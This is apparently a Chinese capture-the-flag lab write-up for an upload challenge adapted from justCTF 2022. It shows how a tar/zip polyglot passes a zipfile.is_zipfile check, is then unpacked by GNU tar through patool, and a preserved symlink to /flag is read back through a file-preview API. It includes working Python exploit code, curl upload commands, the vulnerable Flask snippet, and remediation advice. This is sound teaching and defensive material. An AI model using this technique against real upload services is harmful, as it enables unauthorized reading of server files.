# 26 格式转换包 WriteUp

## 1. 关卡信息

- 系统：Quire Docs
- 栈：Python 3.12 / Flask 3.0.3 / patool 4.0.7 / GNU tar（容器内 tar (GNU tar) 1.35）/ SQLite
- 容器端口：18326（宿主机）→ 8000（容器）
- 镜像名：26-format-convert-web
- flag 环境变量：`PALA_FLAG` / `LAB_FLAG`，入口写入 `/flag`；未注入时拒绝启动

## 2. 环境与启动

```bash
cd upload-labs-next/systems/quire-docs/levels/26-format-convert
docker compose -f docker/docker-compose.yaml up -d --build
```
依赖：flask==3.0.3、gunicorn==22.0.0、patool==4.0.7（纯 Python wheel）及 flask 传递依赖，全部以 wheel 放入 src/wheels/ 离线安装。tar 使用 python:3.12-slim（Debian bookworm）基础镜像自带的 GNU tar。
compose 限制：仅绑定 127.0.0.1:18326，mem_limit 512m，cpus 0.5，无特权。

## 3. 业务链路

首页列出解包作业 → 「格式转换」页上传转换包 → 服务端先做完整性校验（只收 ZIP）→ 转换引擎识别格式并解包 → 作业详情页逐个预览文件内容。

## 4. 相关源码

关键文件：src/app.py。

- api_extract()（约 100–150 行）：
```python
if not zipfile.is_zipfile(archive_path):
    return jsonify({"error": "..."}), 415
engine_fmt, _comp = patoolib.get_archive_format(archive_path)
if engine_fmt == "zip":
    with zipfile.ZipFile(archive_path) as zf:
        zf.extractall(unpack_dir)
else:
    patoolib.extract_archive(archive_path, outdir=unpack_dir, ...)
```
- read_files()（约 84–97 行）：解包后逐个 open() 读取文件内容返回 JSON，跟随符号链接。
- 玩家页面只显示「完整性校验：zip」「引擎识别格式：tar」，不出现库名（无剧透）。

## 5. 根因

一句话：完整性门（zipfile.is_zipfile，从文件尾部找 ZIP 目录签名）与解包路由（patool 按扩展名/内容识别格式）对同一个文件可以得出不同结论。构造 tar 在前、zip 目录在后的多义文件：is_zipfile 判它是 ZIP 放行，patool 判它是 tar 走 GNU tar 解包，tar 语义保留符号链接，read_files 跟随链接读出 /flag。

## 6. 复现步骤

1. 启动并确认正常 zip 业务：
```bash
cd upload-labs-next/systems/quire-docs/levels/26-format-convert && docker compose -f docker/docker-compose.yaml up -d --build
python3 - <<'PY'
import zipfile
with zipfile.ZipFile('normal.zip','w') as z: z.writestr('guide.txt','hello')
PY
curl -F 'archive=@normal.zip' http://127.0.0.1:18326/api/extract
```
2. 构造多义包（tar 头在前，含指向 /flag 的符号链接；真 zip 作为最后一个成员，其目录签名落在文件尾部窗口内）：
```bash
python3 - <<'PY'
import zipfile, tarfile, io
buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w') as z:
    z.writestr('a.txt', 'inner zip payload')
inner = buf.getvalue()
with tarfile.open('payload.tar', 'w') as t:
    li = tarfile.TarInfo(name='leak.txt'); li.type = tarfile.SYMTYPE; li.linkname = '/flag'
    t.addfile(li)
    zi = tarfile.TarInfo(name='a.zip'); zi.size = len(inner)
    t.addfile(zi, io.BytesIO(inner))
print(zipfile.is_zipfile('payload.tar'))  # True
PY
```
3. 上传并读预览：
```bash
curl -F 'archive=@payload.tar' http://127.0.0.1:18326/api/extract
# detection: integrity_check=zip, engine_format=tar
curl http://127.0.0.1:18326/api/jobs/<id>/files
# files["leak.txt"] == <注入的 flag>
```
4. 交叉验证：docker exec quire-26 cat /flag 逐字符一致；docker exec stat 确认解出的是真符号链接。

## 7. flag 获取与验证

作业详情 JSON / 页面预览中的 leak.txt 内容即 /flag，<注入的 flag>（checks/solve.sh 与容器内 /flag 逐字符比对）。

### 验证与结果

1. 断言取目录错误：首版用 ls | tail -1 取作业目录验证 symlink，字典序命中了 zip 负对照作业的 leak.txt（普通文件），误报失败；改为在容器内遍历找 -L 为真的目录。
2. set -e + pipefail 陷阱：容器内 for 循环最后一个 [ -L ] 测试为假使 sh -c 退出码 1，命令替换赋值触发 set -e 直接退出；循环尾部补 true。
3. patool 4.0.7 的 get_archive_format 对 payload.tar 返回 ('tar', None)，按扩展名路由 tar，与预期一致；patool 为纯 Python wheel，可离线安装。
4. 纯 zip 携带 symlink 条目（external_attr 0o120777<<16）经 zipfile.extractall 落盘为普通文件，内容为目标路径字符串——该行为构成负对照断言基础。

## 8. 修复建议

1. 校验与解包必须使用同一解析器、同一格式结论：以 patool 识别结果为准做准入，或以 is_zipfile 通过后用 zipfile 解包。
2. 解包一律使用「不解引用、不还原链接」的安全模式（Python zipfile 天然不还原 symlink；tar 用 --no-same-owner 且过滤 symlink/hardlink 成员）。
3. 读取解包产物时做根目录断言（realpath 仍位于解包目录内），阻断链接逃逸。

## 9. 与真实来源的差异声明

来源：justCTF 2022 Symple Unzipper（题解 https://sechub.in/view/2569427 ，含原题核心代码，本次已取得并核对）。原题是 FastAPI 单接口服务：is_zipfile 门 + patool extract_archive 解一切，zip 分支依赖系统 unzip。本关改编点：
- 业务外壳改为 Quire Docs 文档库（作业列表/详情页），原题无前端。
- zip 分支显式走 Python zipfile 原生解包（不还原 symlink），使「只用 zip 失败」成为可断言的稳定行为；原题容器内 zip 分支取决于系统 unzip 是否还原链接，行为依环境而定。
- flag 从原题的 flag.txt（应用同目录）改为 /flag。
机制核心（双格式多义文件、symlink 保留、read_files 跟随）与原题一致。版本记录：Python 3.12（zipfile 标准库）、patool 4.0.7、GNU tar 1.35（bookworm）。

## 10. 检测与防御视角

- 审计「校验用 A 库、处理用 B 库」的双解析面：任何 gate 与 executor 的组合都要问一句两者结论是否总是一致。
- 多义文件（polyglot）是解析器分歧类问题的通用探针。
